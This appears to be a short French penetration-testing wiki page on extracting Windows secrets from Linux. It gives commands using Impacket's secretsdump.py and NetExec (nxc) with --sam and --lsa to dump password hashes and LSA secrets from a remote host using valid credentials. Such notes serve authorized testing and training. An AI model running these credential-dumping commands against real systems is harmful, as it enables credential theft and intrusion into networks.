---
icon: key
---

# Extraction depuis Linux

### Avec Impacket

Si l’on possède des identifiants valides avec les droits nécessaires, on peut utiliser :

```bash
secretsdump.py user1:Password@172.16.0.10
```

Cette commande tente d’extraire les secrets accessibles sur la machine distante.

<figure><img src="../../.gitbook/assets/image (3303).png" alt=""><figcaption></figcaption></figure>

### Avec NetExec / CrackMapExec

Selon l’outil utilisé, la commande peut être exécutée avec `nxc`.

Extraction SAM :

```bash
nxc smb 172.16.0.10 -u user1 -p 'Password' --sam
```

<figure><img src="../../.gitbook/assets/image (3304).png" alt=""><figcaption></figcaption></figure>

Extraction LSA :

```bash
nxc smb 172.16.0.10 -u user1 -p 'Password' --lsa
```

Ces commandes nécessitent des permissions adaptées sur la machine cible.

<figure><img src="../../.gitbook/assets/image (3305).png" alt=""><figcaption></figcaption></figure>
